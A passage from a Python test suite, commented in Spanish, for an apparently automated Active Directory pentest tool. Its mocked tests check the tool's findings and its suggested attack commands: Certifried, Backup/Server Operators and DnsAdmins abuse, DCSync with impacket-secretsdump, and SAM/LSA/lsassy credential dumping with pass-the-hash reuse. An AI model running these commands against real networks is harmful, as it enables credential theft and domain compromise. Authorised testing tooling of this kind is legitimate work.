            return 0, "MachineAccountQuota: 10"
        if cmd[0] == "certipy" and "find" in cmd:
            return 0, _CF_FIND
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_certfried
    _ceres_cf = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_cf, "FAKE_NXC", "ldap", "10.0.0.1", "jdoe", "Passw0rd!", False, False, True,
                   389, 389, None, domain="corp.local")
    finally:
        globals()["run_capture"], globals()["certipy_bin"] = _real_rc_cf, _real_certipy_cf
    assert any("Certifried" in n and "CVE-2022-26923" in n and "account create" in n and "dNSHostName" in n
               for n in _ceres_cf["next"]), _ceres_cf["next"]
    # con MAQ=0 NO se sugiere (evita ruido): mismo escenario, solo cambia la cuota
    globals()["certipy_bin"] = lambda: "certipy"
    def _fake_ce_certfried0(cmd, timeout=None, quiet=False, **kw):
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 0"
        return _fake_ce_certfried(cmd, timeout, quiet, **kw)
    globals()["run_capture"] = _fake_ce_certfried0
    _ceres_cf0 = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_cf0, "FAKE_NXC", "ldap", "10.0.0.1", "jdoe", "Passw0rd!", False, False, True,
                   389, 389, None, domain="corp.local")
    finally:
        globals()["run_capture"], globals()["certipy_bin"] = _real_rc_cf, _real_certipy_cf
    assert not any("Certifried" in n for n in _ceres_cf0["next"]), _ceres_cf0["next"]

    # Backup Operators + SeBackupPrivilege (operator-asked, caso real: zximena448 con 'nxc smb IP
    # -u zximena448 -p internet -M backup_operator' volcó SAM/SECURITY/SYSTEM sin ser admin de
    # dominio — palantir no lo detectaba). Si la credencial aportada está entre los miembros:
    # hallazgo CRÍTICA + next-step MANUAL con '-M backup_operator'; nunca ejecutado por palantir
    # (confirmado leyendo el código fuente real del módulo: intenta pass-the-hash + NTDS dump
    # automático, es explotación activa, no un check de solo lectura).
    def _fake_ce_bkop(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, ""
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 10"
        if "--groups" in cmd and cmd[-1] == "Backup Operators":
            return 0, "LDAP 10.0.0.1 389 DC01 zximena448"
        if "--groups" in cmd and cmd[-1] == "Domain Admins":
            return 0, "LDAP 10.0.0.1 389 DC01 Administrator\nLDAP 10.0.0.1 389 DC01 admin"
        if "--groups" in cmd and cmd[-1] == "Enterprise Admins":
            return 0, "LDAP 10.0.0.1 389 DC01 Administrator"
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_bkop
    _ceres_bkop = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_bkop, "FAKE_NXC", "ldap", "10.0.0.1", "zximena448", "internet", False, False, True,
                   389, 389, None, domain="soupedecode.local")
    finally:
        globals()["run_capture"] = _real_rc_ce
    assert any(s == "critica" and "MIEMBRO de 'Backup Operators'" in t and "zximena448" in t
               for s, t in _ceres_bkop["findings"]), _ceres_bkop["findings"]
    assert any("nxc smb 10.0.0.1 -u zximena448 -p internet -M backup_operator" in n for n in _ceres_bkop["next"]), _ceres_bkop["next"]
    # el finding genérico de membresía sigue saliendo igual (no lo pisa el nuevo)
    assert any(s == "alta" and "'Backup Operators' — 1 miembro(s): zximena448" in t for s, t in _ceres_bkop["findings"]), _ceres_bkop["findings"]

    # Si la credencial aportada NO está entre los miembros de Backup Operators (otro usuario sí lo
    # está), NO debe salir el hallazgo crítico ni el next-step — solo el genérico de membresía.
    def _fake_ce_bkop_other(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, ""
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 10"
        if "--groups" in cmd and cmd[-1] == "Backup Operators":
            return 0, "LDAP 10.0.0.1 389 DC01 otrousuario"
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_bkop_other
    _ceres_bkop2 = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_bkop2, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local")
    finally:
        globals()["run_capture"] = _real_rc_ce
    assert not any("MIEMBRO de 'Backup Operators'" in t for _s, t in _ceres_bkop2["findings"]), _ceres_bkop2["findings"]
    assert not any("backup_operator" in n for n in _ceres_bkop2["next"]), _ceres_bkop2["next"]
    assert any(s == "alta" and "'Backup Operators' — 1 miembro(s): otrousuario" in t for s, t in _ceres_bkop2["findings"])

    # Server Operators: control por defecto sobre HKLM\SYSTEM\CurrentControlSet\Services\* →
    # reconfigurar un servicio existente y arrancarlo como SYSTEM (impacket-services, nunca
    # ejecutado por palantir — ver _attach_cmd: Quick Wins debe usar ESTE comando, no uno ajeno).
    def _fake_ce_srvop(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, ""
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 10"
        if "--groups" in cmd and cmd[-1] == "Server Operators":
            return 0, "LDAP 10.0.0.1 389 DC01 svc_backup"
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_srvop
    _ceres_srvop = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_srvop, "FAKE_NXC", "ldap", "10.0.0.1", "svc_backup", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local")
    finally:
        globals()["run_capture"] = _real_rc_ce
    assert any(s == "critica" and "MIEMBRO de 'Server Operators'" in t and "svc_backup" in t
               for s, t in _ceres_srvop["findings"]), _ceres_srvop["findings"]
    assert any("impacket-services" in n and "config -name <SERVICIO_EXISTENTE>" in n for n in _ceres_srvop["next"]), _ceres_srvop["next"]
    assert any("change -name <SERVICIO_EXISTENTE>" in n for n in _ceres_srvop["next"]), _ceres_srvop["next"]
    assert any("start -name <SERVICIO_EXISTENTE>" in n for n in _ceres_srvop["next"]), _ceres_srvop["next"]
    _srvop_cmdfor = _ceres_srvop.get("_cmd_for", {})
    _srvop_key = next(t for t in _srvop_cmdfor if "Server Operators" in t)
    assert len(_srvop_cmdfor[_srvop_key]) == 4, _srvop_cmdfor[_srvop_key]   # config/change/start/restaurar

    # Print Operators / DnsAdmins: sin un comando de Linux de un solo paso real (SeLoadDriverPrivilege
    # y dnscmd.exe respectivamente) — se avisa de la vía real, sin inventar un comando que no existe.
    def _fake_ce_po_da(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, ""
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 10"
        if "--groups" in cmd and cmd[-1] == "Print Operators":
            return 0, "LDAP 10.0.0.1 389 DC01 jon"
        if "--groups" in cmd and cmd[-1] == "DnsAdmins":
            return 0, "LDAP 10.0.0.1 389 DC01 jon"
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_po_da
    _ceres_po_da = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_po_da, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local")
    finally:
        globals()["run_capture"] = _real_rc_ce
    assert any(s == "critica" and "MIEMBRO de 'Print Operators'" in t and "SeLoadDriverPrivilege" in t
               for s, t in _ceres_po_da["findings"]), _ceres_po_da["findings"]
    assert any(s == "critica" and "MIEMBRO de 'DnsAdmins'" in t and "ServerLevelPluginDll" in t
               for s, t in _ceres_po_da["findings"]), _ceres_po_da["findings"]
    assert any("evil-winrm -i 10.0.0.1 -u jon -p Welcome1" in n and "SeLoadDriverPrivilege" in n for n in _ceres_po_da["next"]), _ceres_po_da["next"]
    assert any("dnscmd" in n and "serverlevelplugindll" in n for n in _ceres_po_da["next"]), _ceres_po_da["next"]

    # Regresión REAL (operador real: Administrator confirmado Domain Admin — Pwn3d! por
    # LDAP/SMB/WINRM/WMI — pero el informe nunca sugirió 'impacket-secretsdump': "no da impacket
    # secretsdump etc, faltan cosas"). Causa real: 'daclread RIGHTS=DCSync' solo mira la ACE
    # DIRECTA del principal (confirmado en nxc/modules/daclread.py: compara el SID del PRINCIPAL
    # contra el trustee de la ACE, sin expandir membresía de grupo) — y el derecho de replicación
    # casi siempre está concedido al SID del GRUPO 'Domain Admins', no al de cada usuario. Ser
    # miembro de 'Domain Admins'/'Enterprise Admins' debe bastar por sí solo, sin depender de esa
    # ACE. El daclread de este fixture devuelve "[*] ok" (sin ACE) a propósito, para que SOLO la
    # vía nueva (membresía) sea la que detecte el DCSync.
    def _fake_ce_da_dcsync(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, ""
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 10"
        if "--groups" in cmd and cmd[-1] == "Domain Admins":
            return 0, "LDAP 10.0.0.1 389 DC01 Administrator\nLDAP 10.0.0.1 389 DC01 admin"
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_da_dcsync
    _ceres_da_dcsync = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_da_dcsync, "FAKE_NXC", "ldap", "10.0.0.1", "Administrator", "8982babd4da89d33210779a6c5b078bd",
                   True, False, True, 389, 389, None, domain="soupedecode.local")
    finally:
        globals()["run_capture"] = _real_rc_ce
    assert any(s == "critica" and "DCSync viable" in t and "miembro de 'Domain Admins'" in t
               for s, t in _ceres_da_dcsync["findings"]), _ceres_da_dcsync["findings"]
    assert any("impacket-secretsdump -just-dc -hashes :8982babd4da89d33210779a6c5b078bd soupedecode.local/Administrator@10.0.0.1" in n
               for n in _ceres_da_dcsync["next"]), _ceres_da_dcsync["next"]
    # el marcador 'DCSync viable' es el MISMO que usa el camino por ACE (_surface_acl_abuse) — un
    # solo hallazgo crítico de DCSync, nunca dos, venga por el camino que venga.
    assert sum("DCSync viable" in t for _s, t in _ceres_da_dcsync["findings"]) == 1, _ceres_da_dcsync["findings"]

    # LDAP primero (_CREDS_PROTO_PRIORITY la pone antes que SMB): si YA sacó la lista COMPLETA
    # de usuarios del dominio, SMB se la ahorra (--users/--rid-brute, mucho más lentos contra un
    # AD grande por SAMR/RID-cycling) y solo hace --pass-pol (SMB-específico, no lo cubre LDAP).
    # Se simula el orden real de provided_creds_check llamando a _creds_enum dos veces —
    # primero ldap, luego smb— con el MISMO set `seen` (ahí es `ad_seen`, compartido entre
    # protocolos para deduplicar hallazgos; aquí además decide el salto).
    _real_rc_skip, _real_rcp_skip = run_capture, globals().get("_run_capture_progressive")
    _real_certipy_skip, _real_have_skip = globals().get("certipy_bin"), globals()["have"]
    globals()["certipy_bin"] = lambda: None
    globals()["have"] = lambda name: False   # sin ldapsearch: fuera de alcance de este test (trusts/pre2k)

    def _fake_ldap_users_rc(cmd, timeout=None, stall_timeout=None, quiet=False, **kw):
        if "--users" in cmd:
            return 0, ("LDAP 10.0.0.1 389 DC01 jon\n"
                       "LDAP 10.0.0.1 389 DC01 asmith\n"
                       "LDAP 10.0.0.1 389 DC01 bjones")
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ldap_users_rc
    globals()["_run_capture_progressive"] = _fake_ldap_users_rc
    _seen_shared = set()
    _ceres_ldap = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_ldap, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, _seen_shared, domain="inlanefreight.local")
    finally:
        globals()["run_capture"] = _real_rc_skip
    assert "usuarios del dominio" in _seen_shared   # LDAP SÍ la metió en el seen compartido con SMB
    assert any("3 usuarios del dominio" in t for _s, t in _ceres_ldap["findings"])

    _smb_cmds = []

    def _fake_smb_skip_rc(cmd, timeout=None, stall_timeout=None, quiet=False, **kw):
        _smb_cmds.append(cmd)
        return 0, "SMB 10.0.0.1 445 DC01 [*] ok"
    globals()["run_capture"] = _fake_smb_skip_rc
    globals()["_run_capture_progressive"] = _fake_smb_skip_rc
    _ceres_smb = _fp("reuse-smb", "x", [445])
    try:
        _creds_enum(_ceres_smb, "FAKE_NXC", "smb", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   445, 445, None, _seen_shared, domain="inlanefreight.local")
    finally:
        globals()["run_capture"], globals()["_run_capture_progressive"] = _real_rc_skip, _real_rcp_skip
        globals()["certipy_bin"], globals()["have"] = _real_certipy_skip, _real_have_skip
    assert not any("--users" in c or "--rid-brute" in c for c in _smb_cmds), _smb_cmds   # SMB se SALTÓ los dos: LDAP ya los tenía
    assert any("--pass-pol" in c for c in _smb_cmds)   # --pass-pol SÍ sigue (SMB-específico, no lo cubre LDAP)
    # Mismo fix de domain que _cc_nxc (Fase 5c) pero en _creds_enum (Fase 5d, vía su ayudante A()):
    # TODO comando SMB/LDAP de esta función debe llevar '-d <domain>' si se conoce, no solo el
    # certipy de más abajo.
    assert all("-d" in c and c[c.index("-d") + 1] == "inlanefreight.local" for c in _smb_cmds), _smb_cmds
    assert any(s == "info" and "me salto --users/--rid-brute" in t for s, t in _ceres_smb["findings"])

    # Fallback: si LDAP no consiguió la lista (0 usuarios, p. ej. acceso LDAP restringido), SMB
    # sigue intentándolo igual — es el fallback, no al revés (misma lógica que "en uno 78 y en
    # otro 0 si lo tiene desactivado").
    globals()["certipy_bin"] = lambda: None
    globals()["have"] = lambda name: False

    def _fake_ldap_zero_rc(cmd, timeout=None, stall_timeout=None, quiet=False, **kw):
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"   # --users sin NINGUNA fila de usuario
    globals()["run_capture"] = _fake_ldap_zero_rc
    globals()["_run_capture_progressive"] = _fake_ldap_zero_rc
    _seen_empty = set()
    _ceres_ldap0 = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_ldap0, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, _seen_empty, domain="inlanefreight.local")
    finally:
        globals()["run_capture"] = _real_rc_skip
    assert "usuarios del dominio" not in _seen_empty   # LDAP NO la consiguió (0 usuarios)

    _smb_cmds0 = []

    def _fake_smb_fallback_rc(cmd, timeout=None, stall_timeout=None, quiet=False, **kw):
        _smb_cmds0.append(cmd)
        return 0, "SMB 10.0.0.1 445 DC01 [*] ok"
    globals()["run_capture"] = _fake_smb_fallback_rc
    globals()["_run_capture_progressive"] = _fake_smb_fallback_rc
    _ceres_smb0 = _fp("reuse-smb", "x", [445])
    try:
        _creds_enum(_ceres_smb0, "FAKE_NXC", "smb", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   445, 445, None, _seen_empty, domain="inlanefreight.local")
    finally:
        globals()["run_capture"], globals()["_run_capture_progressive"] = _real_rc_skip, _real_rcp_skip
        globals()["certipy_bin"], globals()["have"] = _real_certipy_skip, _real_have_skip
    assert any("--users" in c for c in _smb_cmds0), _smb_cmds0   # fallback: SMB SÍ lo intenta (LDAP no lo consiguió)
    assert any("--rid-brute" in c for c in _smb_cmds0), _smb_cmds0
    assert not any("me salto --users/--rid-brute" in t for _s, t in _ceres_smb0["findings"])

    # _smb_ad_enum: con la MISMA salida real de arriba, --pass-pol ahora también sale como
    # hallazgo 'info' (antes solo se leía en commands.log salvo lockout None/0).
    _real_rc_smbad = run_capture

    def _fake_smbad_rc(cmd, timeout=None, **kw):
        return (0, _ppol_out) if cmd[-1] == "--pass-pol" else (0, "SMB x 445 DC  [*] ok")
    globals()["run_capture"] = _fake_smbad_rc
    _real_rcp_smbad = globals().get("_run_capture_progressive")
    globals()["_run_capture_progressive"] = lambda cmd, timeout=None, stall_timeout=None, quiet=False: _fake_smbad_rc(cmd, timeout=timeout)
    try:
        _smbad_res = _fp("reuse", "x", [445])
        _smb_ad_enum(_smbad_res, "FAKE_NXC", "10.0.0.1", auth_user="", anon_readable=True)
    finally:
        globals()["run_capture"] = _real_rc_smbad
        globals()["_run_capture_progressive"] = _real_rcp_smbad
    assert any(s == "info" and "política de contraseñas" in t and "longitud mínima 8" in t
               for s, t in _smbad_res["findings"])
    assert not any("sin bloqueo" in t for _, t in _smbad_res["findings"])   # lockout=5: no es el caso débil (ninguna severidad)

    # #15/#22: sesión nula aceptada pero SIN lectura real (RestrictAnonymous: rid-brute sin datos,
    # anon_readable=False) → _smb_ad_enum NO lanza --users/--computers/--pass-pol (round-trips
    # inútiles sobre el túnel). Antes 'Null Auth:True' ponía anon_readable=True y la compuerta se
    # abría en todo DC. El rid-brute SÍ se intenta siempre (puede sacar nombres por IPC$).
    _gate_cmds = []
    def _fake_gate_rc(cmd, timeout=None, **kw):
        _gate_cmds.append(cmd)
        return (0, "SMB 10.0.0.1 445 DC [-] STATUS_ACCESS_DENIED")
    globals()["run_capture"] = _fake_gate_rc
    globals()["_run_capture_progressive"] = lambda cmd, timeout=None, stall_timeout=None, quiet=False: _fake_gate_rc(cmd)
    try:
        _gate_res = _fp("reuse", "x", [445])
        _smb_ad_enum(_gate_res, "FAKE_NXC", "10.0.0.1", auth_user="", anon_readable=False)
    finally:
        globals()["run_capture"] = _real_rc_smbad
        globals()["_run_capture_progressive"] = _real_rcp_smbad
    assert any("--rid-brute" in c for c in _gate_cmds), _gate_cmds   # el rid-brute SÍ se intenta
    assert not any(("--users" in c or "--computers" in c or "--pass-pol" in c) for c in _gate_cmds), _gate_cmds

    # #18: el RID cycling anónimo filtra cuentas de equipo ($) del hallazgo y de ad_users.txt
    # (igual que el camino credencializado _surface_ad_enum).
    _rid_out = ("SMB 10.0.0.1 445 DC 500: CORP\\Administrator (SidTypeUser)\n"
                "SMB 10.0.0.1 445 DC 1001: CORP\\DC01$ (SidTypeUser)\n"
                "SMB 10.0.0.1 445 DC 1103: CORP\\alice (SidTypeUser)\n"
                "SMB 10.0.0.1 445 DC 512: CORP\\Domain Admins (SidTypeGroup)\n")
    globals()["_run_capture_progressive"] = lambda cmd, timeout=None, stall_timeout=None, quiet=False: (0, _rid_out)
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, "SMB x 445 DC [*] ok")
    try:
        _rid_res = _fp("reuse", "x", [445])
        _smb_ad_enum(_rid_res, "FAKE_NXC", "10.0.0.1", auth_user="", anon_readable=False)
    finally:
        globals()["run_capture"] = _real_rc_smbad
        globals()["_run_capture_progressive"] = _real_rcp_smbad
    _rid_find = [t for s, t in _rid_res["findings"] if "RID cycling" in t and "usuarios" in t]
    assert _rid_find and "alice" in _rid_find[0] and "Administrator" in _rid_find[0], _rid_find
    assert "DC01$" not in _rid_find[0], _rid_find
    # #11: equipos ($) y grupos del RID cycling salen como 'info' aparte de los usuarios.
    assert any(s == "info" and "cuenta(s) de equipo" in t and "DC01$" in t for s, t in _rid_res["findings"]), _rid_res["findings"]
    assert any(s == "info" and "grupo(s)" in t and "Domain Admins" in t for s, t in _rid_res["findings"]), _rid_res["findings"]

    # fp_smb SIN nxc/netexec instalado: 'getdompwinfo' (añadido a la cadena de rpcclient) es el
    # único fallback de política de contraseñas por sesión nula — antes, sin nxc, fp_smb no
    # sacaba pass-pol en absoluto (HTB Academy, "Obtaining the Password Policy using rpcclient").
    _real_nxcbin7, _real_have7, _real_rc7 = nxc_bin, globals()["have"], run_capture
    globals()["nxc_bin"] = lambda: None
    globals()["have"] = lambda name: name == "rpcclient"   # sin smbclient: menos ruido en este test

    def _fake_smb_norpc_rc(cmd, timeout=None, **kw):
        if cmd and cmd[0] == "rpcclient":
            return 0, "srvinfo ok\n" + _dompw_out
        raise AssertionError(f"comando inesperado (nxc no debería lanzarse sin nxc_bin): {cmd}")
    globals()["run_capture"] = _fake_smb_norpc_rc
    try:
        _smb_nonxc = fp_smb("10.0.0.1", [{"port": 445}],
                            [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["nxc_bin"], globals()["have"], globals()["run_capture"] = _real_nxcbin7, _real_have7, _real_rc7
    assert "getdompwinfo" in _smb_nonxc["steps"][0]["cmd"]
    assert any(s == "info" and "política de contraseñas" in t and "longitud mínima 8" in t
               for s, t in _smb_nonxc["findings"])

    # _surface_ad_enum CON 'seen' compartido: desde que la Fase 5d tiene un footprint-dict
    # POR PROTOCOLO (ver provided_creds_check), SMB y LDAP ya NO comparten 'res' — sin un
    # 'seen' común, el mismo hallazgo de AD se duplicaría (una vez en cada protocolo). Bug
    # real encontrado al agrupar el informe por protocolo: "AD (cred hwilliam): N usuarios…"
    # salía en SMB Y en LDAP a la vez contra el mismo DC.
    _ad_smb, _ad_ldap = _fp("reuse-smb", "x", [445]), _fp("reuse-ldap", "x", [389])
    _shared_seen = set()
    _surface_ad_enum(_ad_smb, "wwhite", "--users", _users_out, seen=_shared_seen)
    _surface_ad_enum(_ad_ldap, "wwhite", "--users", _users_out, seen=_shared_seen)
    assert sum("usuarios del dominio" in t for _, t in _ad_smb["findings"]) == 1
    assert sum("usuarios del dominio" in t for _, t in _ad_ldap["findings"]) == 0   # ya lo puso SMB: LDAP no lo repite

    # _dump_sam_lsa: mockeando nxc_bin/run_capture con esas MISMAS salidas reales, comprueba
    # que llama a 'nxc smb ip -u ... -p ... --sam', '--lsa' y '-M lsassy' (sin --local-auth:
    # reutiliza tal cual la autenticación que ya dio Pwn3d!), que la contraseña del operador
    # sale en claro en el output guardado por defecto (enmascarable con --hide-secrets) y que
    # el hash/secreto DESCUBIERTO siempre sale en claro (es la entrega, no se enmascara nunca),
    # y que las severidades son las esperadas (cuenta con hash vacío y LSA en texto claro →
    # crítica; hash NTLM normal → alta). Sin sesión activa en este fixture → lsassy responde
    # "No credentials found" (sin acierto, ni ruido en el pool).
    _real_nxc_bin3, _real_run_capture3 = nxc_bin, run_capture
    _dump_cmds = []

    def _fake_dump_run_capture(cmd, timeout=None, quiet=False, **kw):
        _dump_cmds.append(cmd)
        if "--sam" in cmd:
            return 0, _sam_out
        if "--lsa" in cmd:
            return 0, _lsa_out
        if "-M" in cmd and "lsassy" in cmd:
            return 0, "SMB  10.129.4.104  445  FRONTDESK01  No credentials found\n"
        if "-M" in cmd and "iis" in cmd:
            return 0, "SMB  10.129.4.104  445  FRONTDESK01  [-] appcmd.exe not found, this module is not applicable\n"
        # Lotes batched nuevos (loot/detección): salida vacía = ningún módulo tiene hallazgo
        # — nxc fallaría limpio cada uno y la función debería seguir sin tirar.
        if "-M" in cmd and "gpp_autologin" in cmd:
            return 0, ""   # batched loot
        if "-M" in cmd and "runasppl" in cmd:
            return 0, ""   # batched detección
        raise AssertionError(f"comando nxc inesperado en _dump_sam_lsa: {cmd}")

    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_dump_run_capture
    try:
        _dres = _fp("reuse", "test", [445])
        _dump_sam_lsa(_dres, "FAKE_NXC", "10.129.4.104", "bob", "HTB_@cademy_stdnt!")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert len(_dump_cmds) == 6 and all("--local-auth" not in c for c in _dump_cmds)   # --sam/--lsa/-M lsassy/-M iis/-M (loot batched)/-M (det batched)
    assert all("HTB_@cademy_stdnt!" not in " ".join(c) for c in _dump_cmds)   # la contraseña nunca va en el argv
    _dsteps_out = " ".join(s["output"] for s in _dres["steps"])
    assert "HTB_@cademy_stdnt!" in _dsteps_out   # la contraseña del operador, en claro por defecto
    assert "3c0e5d303ec84884ad5c3b7876a06ea6" in _dsteps_out and "Password123" in _dsteps_out   # el hash/secreto DESCUBIERTO, en claro (es la entrega)
    globals()["SHOW_SECRETS"] = False
    _dump_cmds_hidden = []
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_dump_run_capture
    try:
        _dres_hidden = _fp("reuse", "test", [445])
        _dump_sam_lsa(_dres_hidden, "FAKE_NXC", "10.129.4.104", "bob", "HTB_@cademy_stdnt!")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
        globals()["SHOW_SECRETS"] = True
    _dsteps_out_hidden = " ".join(s["output"] for s in _dres_hidden["steps"])
    assert "HTB_@cademy_stdnt!" not in _dsteps_out_hidden   # --hide-secrets: la contraseña del operador, enmascarada
    assert "3c0e5d303ec84884ad5c3b7876a06ea6" in _dsteps_out_hidden   # el hash/secreto DESCUBIERTO sigue en claro (--hide-secrets no lo toca)
    _dfindings = {(s, t) for s, t in _dres["findings"]}
    assert any(s == "critica" and "Administrator" in t and "VACÍA" in t for s, t in _dfindings)
    assert any(s == "alta" and "bob" in t and "3c0e5d303ec84884ad5c3b7876a06ea6" in t for s, t in _dfindings)
    assert any(s == "critica" and "frontdesk:Password123" in t for s, t in _dfindings)
    assert any(s == "alta" and "DPAPI" in t for s, t in _dfindings)
    # #28: dos cuentas locales con el MISMO hash NT (misma contraseña, reuso) → hallazgo de reuso.
    _sam_reuse = (
        "SMB x 445 H [*] Dumping SAM hashes\n"
        "SMB x 445 H alice:1001:aad3b435b51404eeaad3b435b51404ee:deadbeefdeadbeefdeadbeefdeadbeef:::\n"
        "SMB x 445 H svc_backup:1002:aad3b435b51404eeaad3b435b51404ee:deadbeefdeadbeefdeadbeefdeadbeef:::\n")
    def _fake_reuse_sam(cmd, timeout=None, quiet=False, **kw):
        if "--sam" in cmd:
            return 0, _sam_reuse
        # Cualquier otro (--lsa, -M lsassy, -M iis, batched loot/detección): salida vacía
        return 0, "SMB x 445 H No credentials found"
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_reuse_sam
    try:
        _dres28 = _fp("reuse", "t", [445])
        _dump_sam_lsa(_dres28, "FAKE_NXC", "10.0.0.1", "bob", "x")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert any(s == "alta" and "MISMO hash NT" in t and "alice" in t and "svc_backup" in t
               for s, t in _dres28["findings"]), _dres28["findings"]

    # #24/#25: tras login válido de DB, sonda de privilegios (SHOW GRANTS: FILE) y tablas de alto valor.
    _real_have_db24, _real_rc_db24 = globals()["have"], run_capture
    def _fake_mysql24(cmd, timeout=None, **kw):
        q = cmd[-1] if cmd else ""
        if "schema_name" in q:
            return 0, "appdb\ninformation_schema"
        if q == "SHOW GRANTS":
            return 0, "GRANT SELECT, FILE ON *.* TO 'svc'@'%'"
        if "information_schema.tables" in q:
            return 0, "appdb\tusers\nappdb\tproducts\nappdb\tsessions_tokens"
        return 0, ""
    globals()["have"], globals()["run_capture"] = (lambda *_a, **_k: True), _fake_mysql24
    try:
        _db24 = _fp("reuse-mysql", "x", [3306])
        _db_enum(_db24, "mysql", "1.2.3.4", 3306, "svc", "pw", None)
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_db24, _real_rc_db24
    assert any(s == "alta" and "FILE" in t and "svc" in t for s, t in _db24["findings"]), _db24["findings"]   # #24
    assert any(s == "alta" and "alto valor" in t and "appdb.users" in t for s, t in _db24["findings"]), _db24["findings"]   # #25

    # --local-auth (palantir): _dump_sam_lsa lo añade a TODAS las llamadas (--sam/--lsa/-M lsassy/
    # -M iis/batched-loot/batched-det) cuando se pide explícitamente — reutiliza el mismo mock
    # de arriba, _dump_cmds ya tiene los 6 comandos SIN la flag; estos 6 nuevos van al final
    # de la misma lista.
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_dump_run_capture
    try:
        _dres3 = _fp("reuse", "test", [445])
        _dump_sam_lsa(_dres3, "FAKE_NXC", "10.129.4.104", "bob", "HTB_@cademy_stdnt!", local_auth=True)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert all("--local-auth" in c for c in _dump_cmds[-6:])

    # _dump_sam_lsa con pool=: alimenta la retroalimentación con lo DESCUBIERTO (cred LSA en claro
    # 'frontdesk:Password123' + hash NTLM de SAM de 'bob' para pass-the-hash).
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_dump_run_capture
    _pool_t = []
    try:
        _dump_sam_lsa(_fp("reuse", "t", [445]), "FAKE_NXC", "10.129.4.104", "bob", "HTB_@cademy_stdnt!", pool=_pool_t)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert any(c["user"] == "frontdesk" and c["secret"] == "Password123" and not c["is_hash"] for c in _pool_t)
    assert any(c["is_hash"] and c["user"] == "bob" for c in _pool_t)

    # _dump_sam_lsa / lsassy: si nxc no logra borrar su propio fichero de volcado en el objetivo
    # ('[OPSEC] Failed to delete...', nxc/modules/lsassy.py, context.log.fail), eso es un hallazgo
    # propio (artefacto de credential dumping dejado atrás) — independiente de si hubo credenciales.
    def _fake_dump_opsec(cmd, timeout=None, quiet=False, **kw):
        if "--sam" in cmd:
            return 0, _sam_out
        if "--lsa" in cmd:
            return 0, _lsa_out
        if "-M" in cmd and "lsassy" in cmd:
            return 0, ("SMB  10.129.4.104  445  FRONTDESK01  No credentials found\n"
                        "SMB  10.129.4.104  445  FRONTDESK01  [-] [OPSEC] Failed to delete lsassy dumper file: "
                        "C$\\Windows\\Temp\\xyz123.tmp\n")
        if "-M" in cmd and "iis" in cmd:
            return 0, "SMB  10.129.4.104  445  FRONTDESK01  [-] appcmd.exe not found, this module is not applicable\n"
        if "-M" in cmd and ("gpp_autologin" in cmd or "runasppl" in cmd):
            return 0, ""   # batched loot/detección: vacío ⇒ ningún módulo tiene hallazgo
        raise AssertionError(f"comando inesperado: {cmd}")
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_dump_opsec
    try:
